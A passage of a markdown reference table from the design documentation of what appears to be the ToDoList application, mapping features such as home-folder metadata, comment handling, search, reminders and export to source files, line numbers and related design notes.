| HomeFolder file metadata as custom attributes | `Core/ToDoList/TDLHomeFolder.cpp:327-357`, `416-434`, `481-525`, `Core/ToDoList/TDCMsg.h:12-16` |
| Per-machine config for placeholders | [GEN-019](GEN-019-per-machine-ini-config.md) |
| Comments control selected-task flow | `Core/ToDoList/ToDoCtrl.cpp:1144` |
| View/comment consumers | `Core/ToDoList/TDLTaskCtrlBase.cpp:2591-2677` |
| Search/filter matching | `Core/ToDoList/ToDoCtrlDataUtils.cpp:381`, `762`, `907` |
| Info tips/reminders | `Core/ToDoList/TDLInfoTipCtrl.cpp:303`, `Core/ToDoList/TDCReminder.cpp:82`, `Core/ToDoList/ToDoCtrlReminders.cpp:715` |
| Export/copy/anonymize | `Core/ToDoList/ToDoCtrlDataUtils.cpp:5314`, `5331`, `Core/ToDoList/TDCAnonymizeTasklist.cpp:136`, `193` |
| Plugin synchronous comments API | `Core/Interfaces/ITaskList.h:122` |
| In-memory model/view binding | `docs/DATA_SOURCE_COUPLING_ANALYSIS.md` §1, §2, §4 |
| Home eager preview and size cap | `Core/ToDoList/TDLHomeFolder.cpp:34`, `481`, `493` |
| Home synthetic tasklist | [GEN-005](GEN-005-home-folder-view.md) |
